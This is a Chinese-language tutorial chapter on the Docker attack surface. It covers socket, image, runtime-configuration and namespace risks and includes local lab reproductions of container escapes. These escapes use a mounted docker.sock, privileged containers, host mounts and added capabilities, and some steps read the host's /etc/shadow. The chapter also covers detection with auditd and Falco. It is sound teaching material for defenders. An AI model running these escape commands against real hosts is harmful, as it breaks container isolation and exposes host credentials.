Docker 攻击面分析
========================================

本节导学
----------------------------------------
学完这一节，你能把一台装了 Docker 的机器拆成四个可检查的面：守护进程与 socket、镜像与供应链、容器运行配置、网络与共享命名空间；并能在本地对三类最常见的逃逸条件（挂载 docker.sock、privileged 容器、挂载宿主目录）各做一次最小复现。

前置知识来自 ``basic/os`` 的进程与权限模型，以及 ``docker/basic`` 的 namespace 与 cgroup。这一节在真实工作里对应两件事：拿到一个容器 shell 之后判断"这算不算已经拿到宿主机"，以及上线前评审一份 compose 文件或一个 Pod 的安全上下文。

原理
----------------------------------------
Docker 没有"虚拟化"这一层。虚拟机里跑的是一个独立内核，容器里跑的只是同一台机器内核上的一个普通进程，外面套了三层包装：namespace 负责"看不见"（进程、网络、挂载点），cgroup 负责"用不多"（CPU、内存、块设备 IO），capability 负责"做不了"（能不能 mount、能不能改时钟、能不能加载内核模块）。

生活化的类比是合租公寓：虚拟机是独栋别墅，出了问题拆掉那一栋；容器是合租房，每户有自己的门牌（namespace）和电表（cgroup），但水管、燃气管、承重墙是共用的。只要有一个室友能拧开总阀门，他的操作就会影响整栋楼。

因果链由此而来：容器与宿主共享内核，所以任何"能触达宿主资源"的配置都会绕开隔离。挂载宿主目录等于直接读写宿主文件；挂载运行时 socket 等于把"在宿主上执行命令"的能力交给容器；``privileged`` 则把全部 capability 与全部设备节点还给容器。这些都不是漏洞，只是配置，但效果与失守等价。

分类与判断
----------------------------------------
按"攻击者从哪里动手"分成四类，每类给一句判据：

- 守护进程与 socket 面：容器里存在 ``/var/run/docker.sock`` 或 ``/run/containerd/containerd.sock``，基本等于宿主权限。判据是能否用该 socket 执行 ``ps`` 并看到不属于自己的容器。
- 镜像与供应链面：镜像来源不可信、基础层含后门、构建过程拉取未固定版本的依赖。判据是 ``docker history`` 里出现无法解释的 ``ADD`` / ``curl`` / ``chmod +x``。
- 容器运行配置面：``privileged``、危险 capability、挂载宿主敏感目录、``--pid=host`` / ``--net=host``。判据是 ``docker inspect`` 的 ``HostConfig`` 里这几项是否为真或非空。
- 网络与共享命名空间面：容器与宿主同栈后，监听在 127.0.0.1 的管理端口、宿主内网段、云元数据地址全部可达。判据是容器内 ``ip addr`` 是否看到宿主网卡。

前置知识速查
----------------------------------------
动手前必须会的五个点，每个配一条可直接执行的示例：

- 查容器配置：``docker inspect CONTAINER | jq '.[0].HostConfig'``，重点看 ``Privileged``、``CapAdd``、``Binds``、``PidMode``。
- 看当前进程的 capability：``capsh --print`` 或 ``grep Cap /proc/self/status``。
- 判断是否在容器内：``ls -la /.dockerenv``、``cat /proc/1/cgroup``、``mount | head``。
- 挂载语义：``-v /host/path:/container/path`` 是绑定挂载，容器内看到的不是副本而是宿主那块目录。
- 临时起一个实验容器：``docker run --rm -it alpine sh``，``--rm`` 保证实验后不留垃圾。

环境准备
----------------------------------------
本节的实验只要一台装了 Docker 的本地机器。不要在生产机上做，也不要把 socket 挂给任何能跑第三方代码的容器。

::

    # 确认版本与运行时
    docker version
    docker info | grep -i -E "runtime|cgroup"

    # 需要真实 CVE 环境时，用 vulhub 目录下对应的 compose
    git clone https://github.com/vulhub/vulhub.git && cd vulhub && ls | head

容器内实验统一用 alpine，体积小、自带 ``sh``；需要 ``capsh`` 时把基础镜像换成 ``debian:stable-slim`` 再 ``apt-get install -y libcap2-bin``。命令里的 ``IMAGE_ID``、``CONTAINER``、``sdX1`` 均为占位符，按本机实际情况替换（``--rm`` 可避免留下实验容器）。

分步实操
----------------------------------------
第一步：先确认自己在不在容器里
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
这一步决定后面所有动作的意义：在宿主机上执行 ``chroot /host`` 是没有意义的，在容器里才有意义。

::

    cat /proc/1/cgroup
    ls -la /.dockerenv
    capsh --print
    mount | grep -E "overlay|docker"

应看到：``/.dockerenv`` 存在；``capsh --print`` 的 ``Current:`` 一行列出当前 capability 集合；根文件系统类型是 ``overlay``。判读方式是三者任一命中即可确认在容器内。cgroup v2 环境下 ``/proc/1/cgroup`` 可能只剩一行 ``0::/``，这时以 ``/.dockerenv`` 与 ``mount`` 两个证据为准。

第二步：挂载了 docker.sock 的情况
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
这是实战中最高频的一类，常见于"为了方便，把 socket 挂进构建容器或监控容器"。

::

    ls -l /var/run/docker.sock
    docker -H unix:///var/run/docker.sock ps
    docker -H unix:///var/run/docker.sock images

应看到：``ps`` 输出的是宿主机上的全部容器，包括你自己这个容器。能执行这两条就说明已经拿到宿主 Docker 的控制权，接下来只是搬运：

::

    docker -H unix:///var/run/docker.sock run -v /:/host --privileged -it alpine chroot /host sh
    # 进入后
    head -1 /etc/shadow
    ls /root

应看到：``/etc/shadow`` 第一行有内容、``/root`` 里是宿主的家目录。判读标准是"能看到宿主 root 的文件"，此时容器隔离已经不存在。

第三步：privileged 容器
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
``--privileged`` 会给容器全部 capability 与全部设备节点，攻击面接近宿主 root。

::

    docker run --rm -it --privileged -v /dev:/dev alpine sh
    # 容器内
    fdisk -l
    mkdir -p /mnt/host && mount /dev/sdX1 /mnt/host && ls /mnt/host

应看到：``fdisk -l`` 列出宿主磁盘与分区；挂载后 ``/mnt/host`` 里是宿主的根目录内容。``sdX1`` 是占位符，必须换成 ``fdisk`` 输出里真实存在的分区名。判读要点是"能对块设备做操作"，这比读到某个文件更彻底。

第四步：挂载宿主目录（hostPath）
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
最朴素也最容易被忽略的一类：只要挂了一个宿主目录，逃逸就取决于那个目录里有什么。

::

    docker run --rm -it -v /:/host alpine sh
    head -1 /host/etc/shadow
    cat /host/etc/crontab
    ls /host/var/lib/docker | head

应看到：三处都能读。如果挂的是 ``/etc``，可以直接改 ``crontab``、改 ``passwd``、往 ``/etc/ld.so.preload`` 写内容；如果挂的是 ``/var/lib/docker``，可以读其他容器的可写层；如果挂的是 ``/``，那就是完整宿主文件系统。

第五步：capability 滥用
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
不开 privileged 也能出问题，关键看加了哪个 capability。

::

    # CAP_DAC_READ_SEARCH：绕过文件读权限检查
    docker run --rm -it --cap-add=DAC_READ_SEARCH -v /etc:/etc2 alpine sh
    chmod 640 /etc2/shadow && head -1 /etc2/shadow

    # CAP_SYS_ADMIN：可以 mount，cgroup v1 下可走 release_agent
    docker run --rm -it --cap-add=SYS_ADMIN alpine sh
    mount -t cgroup -o memory none /tmp/cg && ls /tmp/cg

应看到：第一条即使 ``shadow`` 权限是 ``640`` 也能读；第二条 ``mount`` 成功、``/tmp/cg`` 下出现 cgroup 文件。cgroup v2 统一层级下 ``release_agent`` 已不可写，这条思路主要针对仍在使用 v1 的老系统，判读时先 ``stat -fc %T /sys/fs/cgroup`` 确认版本。

第六步：共享命名空间与网络
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
``--pid=host`` 与 ``--net=host`` 不会直接给文件权限，但会暴露大量信息，也为后续利用铺路。

::

    docker run --rm -it --pid=host --net=host alpine sh
    ps aux | head -20
    ip addr
    ss -lntp 2>/dev/null | head

应看到：``ps`` 里出现宿主进程（PID 1 通常是 systemd 或 init）；``ip addr`` 里是宿主网卡而不是 ``172.17.0.x``；``ss`` 能看到只监听在 ``127.0.0.1`` 的管理端口。判读要点是"127.0.0.1 现在对我来说是可达的"，这是从容器打宿主管理面的常见入口。

第七步：镜像与供应链的最小检查
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
前面几步假设容器已经起来了，这一步回答"这个镜像本身可不可信"。

::

    docker history --no-trunc IMAGE_ID | head -20
    docker inspect IMAGE_ID | grep -i -E "\"User\"|Env"
    trivy image --severity HIGH,CRITICAL IMAGE_ID

应看到：``history`` 里出现来源不明的下载与解压；``"User": ""`` 表示以 root 运行；``trivy`` 给出高危 CVE 清单。判读时把"历史层里有网络下载"和"以 root 运行"当两个独立风险，它们叠加时才最容易做成供应链投毒。

第八步：检测侧怎么看见这些动作
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
逃逸动作在主机上有明确痕迹，这一节的价值在于"做完实验顺手确认能被发现"。

::

    # auditd：记录容器内的 mount 行为
    -a always,exit -F arch=b64 -S mount -F auid>=1000 -F auid!=-1 -k container_mount

应看到：``ausearch -k container_mount`` 能拉到记录；Falco 默认规则集里的 ``Terminal shell in container`` 与 ``Launch Privileged Container`` 会在对应动作时输出告警，包含容器 ID 与命令行。判读标准是"动作与告警能对上"，对不上说明规则被裁掉了或根本没部署。

验证与判读
----------------------------------------
三条成功判据按严重程度递增：能读宿主敏感文件（``/etc/shadow``、``/root`` 下的私钥）是文件级读取；能列宿主进程与容器说明信息面完全打开；能写宿主文件或操作块设备即完整失守，可以直接落地持久化。

失败时先查这三件事：挂载是否真的存在（用 ``docker inspect`` 看 ``Mounts``，而不是看启动命令）；当前用户是否在 ``docker`` 组（在组里等于免密 root）；``dmesg | tail`` 是否有 SELinux、AppArmor 的拒绝记录，很多"命令没反应"其实是安全模块拦住了。

常见坑
----------------------------------------
- 在宿主机上做"逃逸实验"：命令当然成功，但什么也没证明，先做第一步确认位置。
- 只看 ``ps`` 里有没有可疑进程：``--pid=host`` 下看到宿主进程是正常的，要看的是自己为什么能看到。
- 把 ``--cap-add=SYS_ADMIN`` 当成"小权限"：它等价于半个 root，能 mount 就能覆盖关键文件。
- cgroup v2 上照抄 v1 的 ``release_agent`` 步骤：文件不可写，白折腾；先确认 cgroup 版本。
- 实验环境不清场：``--rm`` 忘了加，跑完留下特权容器和挂载点，反而自己制造了风险。

练习
----------------------------------------
1. 用 ``docker inspect`` 找出本机上所有 ``Privileged=true`` 的容器，列出它们的镜像与启动者。
2. 只挂载 ``/etc`` 的情况下，构造一条"不改密码也能拿到 shell"的路径并说明每一步依赖什么权限。
3. 在容器内用 ``--net=host`` 找到宿主上只监听 127.0.0.1 的一个服务，并给出它是做什么的判断依据。
4. 写一条 auditd 规则，覆盖"容器内读取宿主 ``/etc/shadow``"，并用 ``ausearch`` 验证命中。
5. 组合题：一个容器同时具备 ``--cap-add=SYS_PTRACE`` 与 ``--pid=host``，说明它为什么可以注入宿主进程，并给出检测思路。

小结
----------------------------------------
容器隔离是三件事的叠加：看不见、用不多、做不了。逃逸的关键不是漏洞，而是某个配置把其中一件还给了容器。判读只看三个证据：能不能读宿主文件、能不能看宿主进程、能不能操作设备。

参考链接
----------------------------------------
- `Docker Engine security <https://docs.docker.com/engine/security/>`_
- `CIS Docker Benchmark <https://www.cisecurity.org/benchmark/docker>`_
- `OWASP Docker Top 10 <https://owasp.org/www-project-docker-top-10/>`_
- `Falco <https://falco.org/>`_
